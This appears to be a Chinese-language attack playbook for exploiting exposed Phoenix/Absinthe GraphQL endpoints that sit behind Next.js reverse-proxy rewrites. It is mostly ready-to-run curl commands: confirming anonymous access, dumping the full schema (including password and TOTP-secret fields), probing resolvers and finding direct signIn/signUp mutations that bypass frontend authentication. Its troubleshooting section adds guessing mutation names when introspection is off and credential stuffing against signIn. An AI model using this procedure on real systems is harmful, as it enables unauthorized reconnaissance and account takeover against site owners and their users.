# Phoenix/Absinthe GraphQL 匿名暴露（Next.js 反代型入口）

## 前置条件

- 目标为 Next.js 前端（响应头 `x-powered-by: Next.js`，页面内 `window.next={version:"14.2.31"}`），
  后端是 Phoenix / Absinthe（GraphQL 响应头 `server: Cowboy`，错误体为 Absinthe 风格
  `{"errors":[{"message":"..."}]}`）。
- 中间件只对**页面路由**生效：`GET /dashboard` → 302 `/api/auth/signin`。
- 但反代/rewrites 把 `/graphql/*` 整段转发到后端，且下列请求**不需要任何
  Cookie / Bearer / CSRF**。
- 从公网可直连（无 Cloudflare）；本机有代理环境时必须 `curl --noproxy '*'`，
  否则常表现为 TLS EOF / 连接重置，会被误判成"目标不可达"。

## 第 1 步：确认匿名可达 + 认出 Absinthe

```bash
curl --noproxy '*' -sk -i -X POST \
  -H 'Content-Type: application/json' \
  -d '{"query":"{__typename}"}' \
  https://HOST/graphql/dashboard
```

命中特征：

```
HTTP/2 200
content-type: application/json
server: Cowboy

{"data":{"__typename":"RootQueryType"}}
```

要点：**路径后缀是任意的**（`dashboard`、`api`、`x` 都行），后缀只是为了让请求落在
rewrites 规则上；不带后缀的 `GET /graphql` 通常会 404
`{"errors":{"detail":"Not Found"}}`，这不代表端点不存在。

## 第 2 步：匿名 introspection，导出完整攻击面

```bash
curl --noproxy '*' -sk -X POST -H 'Content-Type: application/json' -d '{
  "query":"query{__schema{queryType{name fields{name args{name type{name kind ofType{name}}}}}} mutationType{name fields{name args{name type{name kind ofType{name}}}}}}}"
}' https://HOST/graphql/dashboard
```

实测导出结果的结构（不同实例字段略有增减，以此形状为模板即可）：

- `RootQueryType` 22 个字段：
  `getAsset, getAssetFolder, getCurrentUser, getPage, getUser, listAssets, listPages,
   listUsers, listLanguages, listTemplates, listProducts, ...`
  以及一批实际挂在 mutation 侧的 `updateUser / createUser / uploadAsset ...`
- `RootMutationType` 32 个字段，关键的无会话前置动作：
  `signIn(email, password) -> Session`
  `signUp(email, firstName, lastName, password) -> User`
  `authTwoFactor(code) -> Session`
  其余管理类：`createUser / updateUser / uploadAsset / createPage / ...`
- 对象类型里直接暴露敏感列名，例如 `User` 的 `password`、`totpSecret`。

只拉类型清单（更快、返回更小）：

```bash
curl --noproxy '*' -sk -X POST -H 'Content-Type: application/json' \
  -d '{"query":"query{__schema{types{name kind}}}"}' \
  https://HOST/graphql/dashboard

curl --noproxy '*' -sk -X POST -H 'Content-Type: application/json' -d '{
  "query":"{__type(name:\"RootMutationType\"){fields{name args{name type{name}}}}}"
}' https://HOST/graphql/dashboard
```

## 第 3 步：给"匿名价值"定性（必做对照）

同一个匿名通道里直接调数据 resolver：

```bash
curl --noproxy '*' -sk -X POST -H 'Content-Type: application/json' -d '{
  "query":"{listUsers(pagination:{page:1,pageSize:50}){pageInfo{currentSize} users{id email role}}}"
}' https://HOST/graphql/dashboard
```

返回：

```json
{"data":{"listUsers":null},"errors":[{"message":"unauthorized","path":["listUsers"]}]}
```

`listPages / listProducts / listLanguages / listTemplates / listAssets / getCurrentUser`
同型 —— 说明 **resolver 层逐条鉴权**，匿名通道拿到的是：

1. 完整 schema（字段、参数、敏感列名）—— 后续打点/构造 payload 的地图；
2. `signIn / signUp / authTwoFactor` 三个前置认证 mutation —— 可绕开前端
   NextAuth Server Action 直连，登录/注册路径不再受页面中间件限制。

## 判据

| 现象 | 结论 |
|---|---|
| `{"data":{"__typename":"RootQueryType"}}` + `server: Cowboy` | 匿名可达 Absinthe，成立 |
| `__schema` 正常返回字段表 | introspection 未关闭，schema 泄露成立 |
| 数据 resolver 返回 `errors[].message == "unauthorized"` | 接口通但 resolver 有鉴权，记为认证通道，**不是**未授权取数 |
| `signIn/signUp` 在字段表中且无需会话调用 | 存在绕开前端认证流的直连入口 |

## 失败时的常见原因

- **404 `{"errors":{"detail":"Not Found"}}`**：路径没带后缀，或该实例的 rewrites
  前缀不是 `/graphql`。试 `/graphql/`、`/graphql/api/graphql`、`/api/graphql`，
  并在 JS bundle 里 grep `graphql` 找出真实前缀（Next.js 的 rewrites 通常能从
  构建产物或 `__NEXT_DATA__` 里反推）。
- **返回 Next.js HTML 或 302 → `/api/auth/signin`**：请求打到了页面路由而不是代理路径，
  说明中间件在同一前缀上确实拦住了页面侧；换带后缀的 POST 再试。
- **introspection 被关**：`{"errors":[{"message":"Introspection is disabled"}]}`。
  这时用字段名猜测法，从最常见的 mutation 开始逐个试：`signIn`、`login`、
  `register`、`signUp`。参数名可按 Absinthe 惯例用 `email/password`、
  `input:{email,password}` 两种形态各打一次，看报错体差异（`Argument "email" ...`
  的报错会直接告诉你签名）。
- **200 但全 `unauthorized`**：正常，接口价值在 schema 与认证 mutation，
  不要在数据 resolver 上反复消耗。
- **TLS EOF / timeout**：九成是本地代理劫持；`--noproxy '*'`，
  必要时 `--connect-to HOST:443:<源站IP>:443`。
- **signUp 返回验证码/邮箱验证要求**：说明该实例开了注册防护，退回
  `signIn` 撞库或找 reset/OTP 相关 mutation，不要硬编注册绕过。